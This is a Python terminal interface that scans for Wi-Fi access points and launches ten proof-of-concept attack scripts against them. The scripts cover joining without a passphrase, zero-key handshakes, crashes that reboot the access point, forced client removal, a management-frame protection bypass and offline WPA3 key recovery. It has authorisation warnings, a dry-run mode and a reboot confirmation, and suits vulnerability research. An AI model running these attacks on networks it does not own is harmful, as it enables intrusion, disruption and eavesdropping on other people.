#!/usr/bin/env python3
"""Text UI (terminal interface) for the proofs of concept in this directory.

    sudo python3 tui.py                  (send frames; needs the injector and a monitor interface)
    python3 tui.py --dry-run             (print the frames, transmit nothing; no root needed)

Screens: interface check, live beacon scan, network list, proof list, and a run screen that shows the
output of the selected script while it runs. The scripts themselves are not changed: this program builds
their command lines, starts them as child processes, shows their output, and stops them on request.
Every child runs in its own process session, so "cancel" ends the script and anything it started.

Use it only against equipment you own or are authorised to test. Two proofs reboot the access point.
"""
import argparse, collections, curses, os, signal, subprocess, sys, threading, time

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
from mtkpoc import dot11 as d
from mtkpoc.air import injector_supports_batch
from run import Sniffer, AKM_NAMES, DHCP_HOSTNAME, CONTROL_STA

SCAN_SECONDS = 6.0
INJECT = os.path.join(HERE, 'inject')
FIELDS_HELP = {
    'ips': 'two IPv4 addresses: an unused LAN address, then the access point LAN address',
    'victim': 'MAC address of a client that is connected to the access point',
    'sta': 'MAC address used as the station address',
    'hold': 'seconds to keep the session online ("inf" = until cancelled, 0 = no hold)',
    'alg': '1 = shared-key algorithm to the victim\'s own BSSID, 0 = open system to another BSSID',
    'pcap': 'path of a capture with one complete WPA3 login',
}


# ---------------------------------------------------------------- proofs

def _psk(net):
    return 2 in net['akms'] or 6 in net['akms']


def _sae(net):
    return 8 in net['akms']


def _any_psk_sae(net):
    return _psk(net) or _sae(net)


PROOFS = [
    dict(n='01', title='join without the passphrase (WPS element)', script='01_wps_ie_assoc_bypass.py',
         ok=lambda net: (True, ''),
         fields=[('ips', '')],
         args=lambda c: (['--arp'] + c['ips'].split()) if len(c['ips'].split()) == 2 else []),
    dict(n='02', title='zero-key handshake through the WPS path (full join, DHCP lease)',
         script='02_zero_pmk_wps_path.py',
         ok=lambda net: (_any_psk_sae(net), 'needs a WPA2-PSK or WPA3-SAE network'),
         fields=[('ips', '192.168.8.214 192.168.8.1'), ('hold', '0')],
         args=lambda c: (['--arp'] + c['ips'].split() + ['--clock-timeout', '15',
                         '--dhcp-hostname', DHCP_HOSTNAME]
                        + (['--hold', c['hold']] if _positive(c['hold']) else [])
                        + (['--mixed-mode'] if _psk(c['net']) and _sae(c['net'])
                           else ['--wpa2'] if _psk(c['net']) else []))),
    dict(n='03', title='zero-key handshake from the address of a WPA3 client that left',
         script='03_stale_sae_zero_pmk.py',
         ok=lambda net: (_sae(net), 'needs a WPA3-SAE network'),
         fields=[('sta', CONTROL_STA)],
         args=lambda c: ['--sta', c['sta']]),
    dict(n='04', title='unencrypted data accepted before the handshake', script='04_preauth_plaintext_data.py',
         ok=lambda net: (_psk(net), 'needs a network with WPA2-PSK enabled'),
         fields=[('ips', '192.168.8.214 192.168.8.1')],
         args=lambda c: c['ips'].split() if len(c['ips'].split()) == 2 else []),
    dict(n='05', title='crash: OWE NULL pointer  (REBOOTS THE ACCESS POINT)', script='05_owe_null_deref_crash.py',
         ok=lambda net: (_any_psk_sae(net), 'needs a WPA2-PSK or WPA3-SAE network'), crash=True,
         fields=[],
         args=lambda c: ['--form', 'wpa2' if _psk(c['net']) else 'wpa3', '--confirm-crash']),
    dict(n='06', title='crash: message-4 NULL pointer  (REBOOTS THE ACCESS POINT)', script='06_msg4_null_deref_crash.py',
         ok=lambda net: (_psk(net), 'needs a network with WPA2-PSK enabled'), crash=True,
         fields=[],
         args=lambda c: ['--confirm-crash']),
    dict(n='07', title='remove a connected client with one Authentication frame',
         script='07_auth_frame_client_removal.py', ok=lambda net: (True, ''), ssid=False,
         fields=[('victim', ''), ('alg', '1')],
         args=lambda c: ['--victim', c['victim'], '--alg', c['alg']]),
    dict(n='08', title='remove a connected client with one 4-address frame',
         script='08_four_address_client_removal.py', ok=lambda net: (True, ''),
         fields=[('victim', '')],
         args=lambda c: ['--victim', c['victim']]),
    dict(n='09', title='unprotected action frame in the name of a PMF client (category bit)',
         script='09_pmf_category_bit.py', ok=lambda net: (True, ''),
         fields=[('victim', '')],
         args=lambda c: ['--victim', c['victim']]),
    dict(n='10', title='recover the session key of a captured WPA3 login (passive, offline)',
         script='sae_state_search.py', ok=lambda net: (_sae(net), 'needs a WPA3-SAE network'),
         offline=True,
         fields=[('pcap', '')],
         args=lambda c: ['--pcap', c['pcap']]),
]


def _positive(text):
    try:
        return float(text) > 0
    except ValueError:
        return False


def _ip(s):
    parts = s.split('.')
    return len(parts) == 4 and all(p.isdigit() and int(p) < 256 for p in parts)


def validate(name, value):
    """Return an error message for a bad field value, or None when it is acceptable."""
    if name == 'ips':
        if not value:
            return None
        parts = value.split()
        if len(parts) != 2 or not all(_ip(p) for p in parts):
            return 'give two IPv4 addresses separated by a space, for example 192.168.8.214 192.168.8.1'
        return None
    if name in ('victim', 'sta'):
        try:
            d.mac(value)
        except ValueError:
            return 'that is not a MAC address (expected aa:bb:cc:dd:ee:ff)'
        return None
    if name == 'hold':
        if value == 'inf':
            return None
        try:
            return None if float(value) >= 0 else 'give a number of seconds, 0, or "inf"'
        except ValueError:
            return 'give a number of seconds, 0, or "inf"'
    if name == 'alg':
        return None if value in ('0', '1') else 'give 0 or 1'
    if name == 'pcap':
        return None if os.path.isfile(os.path.expanduser(value)) else 'no such file: %s' % value
    return None


def build_command(proof, ctx):
    """The full command line for one proof and one context (dict with iface, bssid, ssid, ...)."""
    values = dict(ctx)
    values['net'] = ctx['net']
    extra = proof['args'](values) if proof['args'] else []
    if proof.get('offline'):
        cmd = [sys.executable, '-I', os.path.join(HERE, proof['script'])] + extra
        if ctx.get('bssid'):
            cmd += ['--bssid', ctx['bssid']]
    else:
        cmd = [sys.executable, os.path.join(HERE, proof['script']),
               '--iface', ctx['iface'], '--bssid', ctx['bssid'],
               '--inject', ctx['inject'], '--tcpdump', ctx['tcpdump']]
        if proof.get('ssid', True):
            cmd += ['--ssid', ctx['ssid']]
        cmd += extra
    if ctx.get('dry') and not proof.get('offline'):
        cmd.append('--dry-run')
    return cmd


# ---------------------------------------------------------------- helpers

def interfaces():
    """Network interfaces that can carry 802.11: monitor links first, then wireless, then wires."""
    out = []
    for name in sorted(os.listdir('/sys/class/net')):
        base = '/sys/class/net/' + name
        try:
            with open(base + '/type') as f:
                kind = int(f.read().strip())
        except (OSError, ValueError):
            continue
        if kind not in (1, 801, 803):
            continue
        driver = ''
        link = os.path.join(base, 'device', 'driver')
        if os.path.exists(link):
            driver = os.path.basename(os.path.realpath(link))
        has_wireless = os.path.isdir(base + '/wireless')
        out.append(dict(name=name, kind=kind, driver=driver, wireless=has_wireless,
                        monitor=kind in (801, 803)))
    order = {803: 0, 801: 1, 1: 2}
    out.sort(key=lambda i: (order.get(i['kind'], 3), not i['wireless'], i['name']))
    return out


def iface_note(entry):
    """Plain-language note about what an interface can probably do."""
    if entry['monitor']:
        return 'monitor mode: can receive; injection depends on the driver'
    if entry['driver'] == 'iwlwifi':
        return 'wireless, but Intel cards cannot transmit injected frames'
    if entry['wireless']:
        return 'wireless, but not in monitor mode'
    if entry['driver'] in ('e1000e', 'igb', 'r8169', 'virtio_net'):
        return 'wired interface'
    return ''


def demo_nets():
    """Two made-up networks, so the screens can be looked at without an adapter."""
    return [
        (d.mac('aa:bb:cc:00:00:01'), dict(ssid='Demo-Home', ch=6, akms=[2, 8], pmf='capable', wps=True,
                                          mtk=True, n=120)),
        (d.mac('aa:bb:cc:00:00:02'), dict(ssid='Demo-Office', ch=36, akms=[8], pmf='required', wps=False,
                                          mtk=True, n=40)),
    ]


def wrap(text, width):
    if width < 1:
        return ['']
    return [text[i:i + width] for i in range(0, len(text), width)] or ['']


class App:
    def __init__(self, scr, args):
        self.scr = scr
        self.args = args
        self.demo = args.demo
        self.iface = args.iface
        self.iface_entry = None
        self.inject = args.inject
        self.tcpdump = args.tcpdump
        self.dry = args.dry_run
        self.dry_fixed = args.dry_run
        self.state = 'START' if args.iface else 'IFACE'
        self.iflist, self.ipos = [], 0
        self.sniffer = None
        self.nets, self.npos = [], 0
        self.scan_until = 0.0
        self.scan_done = False
        self.net = None
        self.bssid = None
        self.ssid = ''
        self.ppos = 0
        self.proof = None
        self.form = None
        self.modal = None
        self.run_state = None
        self.message = ''
        self.spinner = 0

    # ---- drawing helpers -------------------------------------------------
    def put(self, y, x, text, attr=0):
        h, w = self.scr.getmaxyx()
        if y < 0 or y >= h or x < 0 or x >= w or not text:
            return
        try:
            self.scr.addnstr(y, x, text, max(0, w - x - 1), attr)
        except curses.error:
            pass

    def pair(self, name):
        return curses.color_pair(self.colors.get(name, 0)) if self.colors else 0

    def top(self, subtitle=''):
        h, w = self.scr.getmaxyx()
        bar = ' mtpoc '
        if subtitle:
            bar += '\u00b7 ' + subtitle + ' '
        if self.dry:
            bar += '\u00b7 DRY RUN (nothing is transmitted) '
        self.put(0, 0, bar.ljust(w - 1), curses.A_REVERSE | curses.A_BOLD)
        self.put(1, 0, self.iface_message())

    def iface_message(self):
        if not self.iface:
            return 'no interface selected yet'
        note = iface_note(self.iface_entry) if self.iface_entry else ''
        return 'interface %s%s%s' % (self.iface, '  \u2014  ' if note else '', note)

    def status(self, keys, extra=''):
        h, w = self.scr.getmaxyx()
        text = (' ' + extra + '  ' if extra else ' ') + keys
        self.put(h - 1, 0, text.ljust(w - 1), curses.A_REVERSE)

    def list_rows(self, rows, pos, top=3):
        """Draw a selectable list; rows = list of (text, attr). Returns the first visible index."""
        h, w = self.scr.getmaxyx()
        space = max(1, h - top - 2)
        first = max(0, min(pos - space + 1, len(rows) - space))
        first = max(0, first)
        for i in range(first, min(len(rows), first + space)):
            text, attr = rows[i]
            y = top + i - first
            if i == pos:
                self.put(y, 0, ' ' * (w - 1), curses.A_REVERSE if not attr & curses.A_DIM else curses.A_REVERSE)
                self.put(y, 0, text, curses.A_REVERSE | curses.A_BOLD)
            else:
                self.put(y, 0, text, attr)
        return first

    # ---- frames ----------------------------------------------------------
    def draw(self):
        self.scr.erase()
        try:
            self.scr.addstr(0, 0, '', 0)
        except curses.error:
            pass
        getattr(self, 'draw_' + self.state.lower())()
        self.scr.refresh()

    def draw_start(self):
        self.top('preparing')
        h, w = self.scr.getmaxyx()
        self.put(3, 2, 'Starting ...')

    def draw_iface(self):
        self.top('step 1 of 4 \u2014 choose the interface')
        h, w = self.scr.getmaxyx()
        self.iflist = self.iflist or interfaces()
        rows = []
        for e in self.iflist:
            note = iface_note(e)
            text = '  %-14s %-22s %-9s %s' % (e['name'], ('monitor' if e['monitor'] else
                                                          'wireless' if e['wireless'] else 'wired'),
                                              e['driver'] or '-', note)
            rows.append((text[:w - 1], 0))
        self.list_rows(rows, self.ipos)
        self.status('[\u2191\u2193] choose   [Enter] use it   [d] dry run   [q] quit',
                    self.message)

    def draw_scan(self):
        self.top('step 2 of 4 \u2014 listening for beacons')
        h, w = self.scr.getmaxyx()
        left = max(0.0, self.scan_until - time.time())
        if self.sniffer is None:
            head = 'starting the receiver ...'
        elif left > 0:
            head = 'listening on the access point channel: %d s  %s' % (int(left + 0.99), '|/-\\'[self.spinner % 4])
        elif not self.nets:
            head = 'no beacons heard. Is %s in monitor mode, and on the AP channel?' % self.iface
        else:
            head = '%d network(s) heard. [Enter] to select one' % len(self.nets)
        self.put(2, 0, head, curses.A_BOLD)
        rows = []
        for bssid, net in self.nets:
            akms = '/'.join(AKM_NAMES.get(a, str(a)) for a in net['akms']) or 'open or WPA1'
            text = '  %s  %-24s ch %-3s %-28s%s%s' % (
                d.macs(bssid), (net['ssid'] or '(hidden)')[:24], str(net['ch'] or '?'), akms,
                '  WPS element' if net['wps'] else '', '  MediaTek element' if net['mtk'] else '')
            rows.append((text[:w - 1], 0))
        if rows:
            self.list_rows(rows, self.npos, top=4)
        self.status('[\u2191\u2193] choose   [Enter] select   [r] scan again   [d] dry run   [q] quit',
                    self.message)

    def draw_menu(self):
        self.top('step 3 of 4 \u2014 choose a proof')
        h, w = self.scr.getmaxyx()
        if self.net:
            akms = '/'.join(AKM_NAMES.get(a, str(a)) for a in self.net['akms']) or 'open or WPA1'
            self.put(2, 0, '%s  "%s"  %s   PMF %s' % (d.macs(self.bssid), self.ssid or '(hidden)', akms,
                                                     self.net['pmf'] or 'off'), curses.A_BOLD)
        rows = []
        for p in PROOFS:
            ok, why = p['ok'](self.net)
            text = '  %s  %s%s' % (p['n'], p['title'], '' if ok else '   [not applicable: %s]' % why)
            rows.append((text[:w - 1], 0 if ok else curses.A_DIM))
        rows.append(('  --  back to the network list', curses.A_DIM))
        self.list_rows(rows, self.ppos, top=4)
        self.status('[\u2191\u2193] choose   [Enter] run   [d] dry run   [q] back',
                    self.message)

    def draw_hidden(self):
        self.top('step 3 of 4 \u2014 hidden network')
        self.put(2, 0, 'The selected network does not send its name. Type the SSID.', curses.A_BOLD)
        self.put(4, 2, self.form['buf'] + '_')
        self.status('[Enter] accept   [Esc] back', self.message)

    def draw_form(self):
        p = self.form['proof']
        self.top('step 3 of 4 \u2014 %s' % p['n'])
        h, w = self.scr.getmaxyx()
        self.put(2, 0, p['title'], curses.A_BOLD)
        field, default = self.form['fields'][self.form['idx']]
        value = self.form['buf']
        self.put(4, 2, FIELDS_HELP.get(field, field))
        self.put(5, 2, 'required' if not default else 'default: %s' % default, curses.A_DIM)
        prompt = '  %s: ' % field
        self.put(7, 0, prompt + value + '_')
        self.status('[Enter] accept   [Esc] cancel   [Ctrl-U] clear', self.message)

    def draw_confirm(self):
        self.top('confirmation')
        h, w = self.scr.getmaxyx()
        lines = [
            'The proof "%s" restarts the access point.' % self.modal['proof']['title'],
            'Everyone on it is disconnected for about a minute.',
            '',
            'Type %s to continue, or press Esc to go back.' % self.modal['word'],
            '',
            '  > ' + self.modal['buf'] + '_',
        ]
        for i, line in enumerate(lines):
            attr = curses.A_BOLD if i == 0 else 0
            self.put(4 + i, 2, line, attr)
        self.status('[Enter] confirm   [Esc] cancel', self.message)

    def draw_run(self):
        r = self.run_state
        self.top('step 4 of 4 \u2014 running %s' % r['proof']['n'])
        h, w = self.scr.getmaxyx()
        if r['rc'] is not None:
            state = 'finished, exit status %s' % r['rc']
        else:
            state = 'stopping ...' if r.get('cancelling') else 'running'
        self.put(2, 0, '%s   %d s   %d line(s)' % (state, int(time.time() - r['t0']), len(r['log'])),
                curses.A_BOLD)
        cmd = ' '.join(r['cmd'])
        for i, chunk in enumerate(wrap(cmd, w - 3)[:2]):
            self.put(3 + i, 2, chunk, self.pair('dim') | curses.A_DIM)
        top = 6
        space = max(1, h - top - 2)
        lines = []
        for raw in r['log']:
            text = raw.replace('\t', '    ')
            if len(text) > w - 2:                       # hex dumps: cut instead of wrapping
                text = text[:w - 5] + '...'
            lines.append(text)
        if r['scroll'] is None:
            view = lines[-space:]
        else:
            end = max(space, len(lines) - r['scroll'])
            view = lines[max(0, end - space):end]
        for i, line in enumerate(view):
            attr = 0
            low = line.lower()
            if 'result: affected' in low or 'result: the access point completed' in low or 'result: pmf bypassed' in low:
                attr = self.pair('ok')
            elif 'result:' in low and 'not reproduced' in low or 'result: not' in low:
                attr = self.pair('err')
            elif line.startswith('RESULT') or 'panic' in low or 'dereference' in low:
                attr = self.pair('warn')
            self.put(top + i, 0, line, attr)
        keys = '[PgUp/PgDn] scroll   [f] follow' if r['rc'] is not None else '[PgUp] scroll   [c] cancel'
        self.status(keys + '   [b] back', self.message)

    # ---- actions --------------------------------------------------------
    def start_scan(self):
        self.close_sniffer()
        self.nets, self.npos = [], 0
        self.scan_done = False
        if self.demo:
            self.nets = demo_nets()
            self.scan_done = True
            self.scan_until = 0.0
            return
        self.scan_until = time.time() + SCAN_SECONDS
        try:
            self.sniffer = Sniffer(self.tcpdump, self.iface)
        except OSError as e:
            self.message = 'could not start tcpdump: %s' % e
            self.sniffer = None

    def close_sniffer(self):
        if self.sniffer:
            try:
                self.sniffer.close()
            except OSError:
                pass
            self.sniffer = None

    def collect_nets(self):
        if not self.sniffer:
            return
        with self.sniffer.lock:
            items = sorted(self.sniffer.nets.items(), key=lambda kv: -kv[1]['n'])
        self.nets = items
        if self.nets:
            self.npos = min(self.npos, len(self.nets) - 1)
        self.scan_done = True

    def configure_iface(self, entry):
        self.iface = entry['name']
        self.iface_entry = entry
        if not self.dry_fixed and not entry['monitor']:
            self.dry = True
            self.message = '%s is not in monitor mode, so DRY RUN is on' % entry['name']
        self.start_scan()
        self.state = 'SCAN'

    def start_run(self, cmd, proof):
        self.run_state = dict(cmd=cmd, proof=proof, log=collections.deque(maxlen=4000),
                              rc=None, t0=time.time(), scroll=None, proc=None, cancelling=False)
        try:
            self.run_state['proc'] = subprocess.Popen(
                cmd, cwd=HERE, stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                text=True, bufsize=1, start_new_session=True)
        except OSError as e:
            self.message = 'could not start the script: %s' % e
            return
        threading.Thread(target=self._reader, args=(self.run_state,), daemon=True).start()
        self.state = 'RUN'

    def _reader(self, r):
        proc = r['proc']
        try:
            for line in proc.stdout:
                r['log'].append(line.rstrip('\n'))
        except (OSError, ValueError):
            pass
        r['rc'] = proc.wait()

    def cancel_run(self, wait=False):
        """Ask the script to stop. The screen stays live: SIGKILL follows in the background."""
        r = self.run_state
        if not r or r['rc'] is not None or not r['proc']:
            return
        if not r.get('cancelling'):
            r['cancelling'] = True
            self.message = 'stopping the script ...'
            try:
                os.killpg(os.getpgid(r['proc'].pid), signal.SIGTERM)
            except OSError:
                return

            def escalate():
                for _ in range(30):
                    if r['rc'] is not None:
                        return
                    time.sleep(0.1)
                try:
                    os.killpg(os.getpgid(r['proc'].pid), signal.SIGKILL)
                except OSError:
                    pass
            threading.Thread(target=escalate, daemon=True).start()
        if not wait:
            return
        for _ in range(60):
            if r['rc'] is not None:
                return
            time.sleep(0.05)

    def finish(self):
        self.close_sniffer()
        self.cancel_run()
        if self.run_state and self.run_state['proc'] and self.run_state['rc'] is None:
            try:
                os.killpg(os.getpgid(self.run_state['proc'].pid), signal.SIGKILL)
            except OSError:
                pass

    # ---- events ---------------------------------------------------------
    def handle(self, ch):
        self.spinner += 1
        if self.state == 'IFACE' and not self.iflist:
            self.iflist = interfaces()
        if self.state == 'SCAN' and self.sniffer and not self.scan_done and time.time() >= self.scan_until:
            self.collect_nets()
        if (isinstance(ch, str) and ch in ('d', 'D') and self.state in ('IFACE', 'SCAN', 'MENU')
                and not self.dry_fixed):
            self.dry = not self.dry
            self.message = 'DRY RUN on: frames are printed, not sent' if self.dry else 'DRY RUN off: frames are sent'
            return
        if ch in (curses.KEY_RESIZE,):
            return
        if self.state == 'IFACE':
            self.key_iface(ch)
        elif self.state == 'SCAN':
            self.key_scan(ch)
        elif self.state == 'MENU':
            self.key_menu(ch)
        elif self.state == 'HIDDEN':
            self.key_hidden(ch)
        elif self.state == 'FORM':
            self.key_form(ch)
        elif self.state == 'CONFIRM':
            self.key_confirm(ch)
        elif self.state == 'RUN':
            self.key_run(ch)

    def key_iface(self, ch):
        if self.iflist:
            if ch in (curses.KEY_UP, 'k'):
                self.ipos = (self.ipos - 1) % len(self.iflist)
            elif ch in (curses.KEY_DOWN, 'j'):
                self.ipos = (self.ipos + 1) % len(self.iflist)
            elif ch in ('\n', '\r'):
                self.configure_iface(self.iflist[self.ipos])
                return
        if ch in ('q', 'Q', '\x03'):
            self.finish()
            self.state = 'QUIT'

    def key_scan(self, ch):
        if ch in ('q', 'Q', '\x03'):
            self.close_sniffer()
            self.state = 'IFACE'
            return
        if ch in ('r', 'R'):
            if self.sniffer:
                self.collect_nets()
            self.start_scan()
            return
        if self.nets:
            if ch in (curses.KEY_UP, 'k'):
                self.npos = (self.npos - 1) % len(self.nets)
            elif ch in (curses.KEY_DOWN, 'j'):
                self.npos = (self.npos + 1) % len(self.nets)
            elif ch in ('\n', '\r'):
                self.bssid, self.net = self.nets[self.npos]
                self.ssid = self.net['ssid']
                self.close_sniffer()
                self.state = 'HIDDEN' if not self.ssid else 'MENU'
                if self.state == 'HIDDEN':
                    self.form = dict(proof=None, fields=[('ssid', '')], idx=0, buf='', after='MENU')
                self.ppos = 0

    def key_menu(self, ch):
        if ch in ('q', 'Q', '\x03'):
            self.state = 'SCAN'
            self.start_scan()
            return
        if ch in (curses.KEY_UP, 'k'):
            self.ppos = (self.ppos - 1) % (len(PROOFS) + 1)
        elif ch in (curses.KEY_DOWN, 'j'):
            self.ppos = (self.ppos + 1) % (len(PROOFS) + 1)
        elif ch in ('\n', '\r'):
            if self.ppos == len(PROOFS):
                self.state = 'SCAN'
                self.start_scan()
                return
            proof = PROOFS[self.ppos]
            ok, why = proof['ok'](self.net)
            if not ok:
                self.message = 'not applicable: %s' % why
                return
            self.message = ''
            if proof['fields']:
                self.proof = proof
                self.form = dict(proof=proof, fields=proof['fields'], idx=0, buf='', values={})
                self.state = 'FORM'
            else:
                self.begin(proof, {})

    def key_hidden(self, ch):
        if ch == '\x1b':
            self.state = 'SCAN'
            self.start_scan()
            return
        if ch in ('\x7f', '\b'):
            self.form['buf'] = self.form['buf'][:-1]
        elif ch in ('\n', '\r'):
            ssid = self.form['buf']
            if not ssid or len(ssid.encode()) > 32:
                self.message = 'give the SSID (1 to 32 characters)'
                return
            self.ssid = ssid
            self.form = None
            self.message = ''
            self.state = 'MENU'
        elif isinstance(ch, str) and ch.isprintable():
            if len(self.form['buf']) < 32:
                self.form['buf'] += ch

    def key_form(self, ch):
        form = self.form
        if ch == '\x1b':
            self.message = ''
            self.state = 'MENU'
            return
        if ch in ('\x7f', '\b'):
            form['buf'] = form['buf'][:-1]
            return
        if ch == '\x15':
            form['buf'] = ''
            return
        if ch in ('\n', '\r'):
            field, default = form['fields'][form['idx']]
            value = form['buf'] or default
            problem = validate(field, value)
            if problem:
                self.message = problem
                return
            form['values'][field] = value
            form['buf'] = ''
            self.message = ''
            form['idx'] += 1
            if form['idx'] >= len(form['fields']):
                self.begin(form['proof'], form['values'])
            return
        if isinstance(ch, str) and ch.isprintable() and len(form['buf']) < 64:
            form['buf'] += ch

    def key_confirm(self, ch):
        modal = self.modal
        if ch == '\x1b':
            self.state = 'MENU'
            self.modal = None
            return
        if ch in ('\x7f', '\b'):
            modal['buf'] = modal['buf'][:-1]
            return
        if ch in ('\n', '\r'):
            if modal['buf'] == modal['word']:
                self.modal = None
                self.begin(modal['proof'], modal['values'])
            else:
                self.message = 'not confirmed; nothing was run'
                self.state = 'MENU'
                self.modal = None
            return
        if isinstance(ch, str) and ch.isprintable() and len(modal['buf']) < 16:
            modal['buf'] += ch

    def key_run(self, ch):
        r = self.run_state
        if ch == '\x1b':
            return
        if ch in ('c', 'C') and r['rc'] is None:
            self.cancel_run()
            return
        if ch in ('q', 'Q', '\x03', 'b', 'B'):
            if r['rc'] is None:
                self.cancel_run()
            self.state = 'MENU'
            self.message = 'last exit status: %s' % r['rc']
            return
        if ch in (curses.KEY_PPAGE, 'u', 'U'):
            r['scroll'] = (r['scroll'] or 0) + max(5, self.scr.getmaxyx()[0] // 2)
        elif ch in (curses.KEY_NPAGE, 'n', 'N'):
            if r['scroll'] is not None:
                r['scroll'] = max(0, r['scroll'] - max(5, self.scr.getmaxyx()[0] // 2))
                if r['scroll'] == 0:
                    r['scroll'] = None
        elif ch in ('f', 'F'):
            r['scroll'] = None

    def begin(self, proof, values):
        """Build the command and either confirm it or start it."""
        ctx = dict(iface=self.iface, bssid=d.macs(self.bssid), ssid=self.ssid,
                   inject=self.inject, tcpdump=self.tcpdump, dry=self.dry, net=self.net, bssid_raw=self.bssid)
        ctx.update(values)
        if 'ips' in ctx and ctx['ips'] and len(ctx['ips'].split()) == 2:
            ctx['ips'] = ' '.join(ctx['ips'].split())
        if 'pcap' in ctx:
            ctx['pcap'] = os.path.expanduser(ctx['pcap'])
        cmd = build_command(proof, ctx)
        if proof.get('crash') and not self.dry:
            self.modal = dict(proof=proof, values=values, word='REBOOT', buf='')
            self.state = 'CONFIRM'
            return
        self.start_run(cmd, proof)

    # ---- main loop ------------------------------------------------------
    def loop(self):
        curses.curs_set(0)
        self.scr.keypad(True)
        self.scr.timeout(120)
        if self.state == 'START':
            for entry in interfaces():
                if entry['name'] == self.iface:
                    self.iface_entry = entry
            if self.iface_entry and not self.iface_entry['monitor'] and not self.dry_fixed:
                self.dry = True
                self.message = '%s is not in monitor mode, so DRY RUN is on' % self.iface
            self.start_scan()
            self.state = 'SCAN'
        if self.demo:
            self.dry = True
            self.message = 'demo mode: made-up network list, DRY RUN on'
        while self.state != 'QUIT':
            self.draw()
            try:
                ch = self.scr.get_wch()
            except curses.error:
                ch = ''
            if ch == '':
                if self.state == 'SCAN' and self.sniffer and not self.scan_done and time.time() >= self.scan_until:
                    self.collect_nets()
                continue
            if self.state == 'QUIT':
                break
            self.handle(ch)
        self.finish()


def main():
    ap = argparse.ArgumentParser(description=__doc__,
                                 formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument('--iface', help='monitor-mode interface (default: choose in the UI)')
    ap.add_argument('--inject', default=INJECT, help='path of the inject program (default %(default)s)')
    ap.add_argument('--tcpdump', default=os.environ.get('TCPDUMP', 'tcpdump'))
    ap.add_argument('--dry-run', action='store_true', help='print the frames and transmit nothing')
    ap.add_argument('--demo', action='store_true',
                    help='show the screens with a made-up network list (no receiver); the proofs still run in dry run')
    ap.add_argument('--selfcheck', action='store_true', help='check the setup and the command lines, then exit')
    a = ap.parse_args()
    if a.selfcheck:
        return selfcheck(a)
    if a.demo and not a.dry_run:
        a.dry_run = True
    if not (os.path.isfile(a.inject) and os.access(a.inject, os.X_OK)):
        print('warning: injector not found at %s; run make first' % a.inject)
    try:
        curses.wrapper(_run, a)
    except KeyboardInterrupt:
        return 0
    return 0


def _run(scr, args):
    app = App(scr, args)
    if curses.has_colors():
        try:
            curses.start_color()
            curses.use_default_colors()
            pairs = dict(ok=curses.COLOR_GREEN, warn=curses.COLOR_YELLOW,
                         err=curses.COLOR_RED, title=curses.COLOR_CYAN, dim=curses.COLOR_WHITE)
            app.colors = {}
            for i, (name, colour) in enumerate(pairs.items(), 1):
                curses.init_pair(i, colour, -1)
                app.colors[name] = i
        except curses.error:
            app.colors = {}
    else:
        app.colors = {}
    app.loop()


def selfcheck(args):
    """Show the setup and the command line each proof would build. Sends nothing."""
    ok = True
    print('python      %s' % sys.version.split()[0])
    print('tcpdump     %s' % (args.tcpdump if os.path.exists(args.tcpdump) or
                              any(os.path.exists(os.path.join(p, args.tcpdump))
                                  for p in os.environ.get('PATH', '').split(':')) else 'NOT FOUND'))
    print('inject      %s%s' % (args.inject, '' if os.path.isfile(args.inject) else '  (NOT BUILT: run make)'))
    print('batch mode  %s' % ('yes' if injector_supports_batch(args.inject) else 'no'))
    for e in interfaces():
        print('%-12s %-8s %-10s %s' % (e['name'], 'monitor' if e['monitor'] else
                                       'wireless' if e['wireless'] else 'wired', e['driver'],
                                       iface_note(e)))
    net = dict(ssid='TestNet', ch=6, akms=[2, 8], pmf='capable', wps=True, mtk=True, n=9)
    ctx = dict(iface='wlan0', bssid='aa:bb:cc:dd:ee:ff', ssid='TestNet', inject=args.inject,
               tcpdump=args.tcpdump, dry=True, net=net)
    print('\ncommand lines (dry run):')
    for proof in PROOFS:
        values = {name: default for name, default in proof['fields']}
        if values.get('victim') == '':
            values['victim'] = '02:00:00:00:00:42'
        if values.get('pcap') == '':
            values['pcap'] = 'login.pcap'
        cmd = build_command(proof, dict(ctx, **values))
        print('  %s  %s' % (proof['n'], ' '.join(cmd).replace(HERE + '/', '')))
        for name, value in values.items():
            if name == 'pcap':
                continue
            if validate(name, value):
                print('     BAD FIELD: %s' % validate(name, value))
                ok = False
    return 0 if ok else 1


if __name__ == '__main__':
    sys.exit(main())
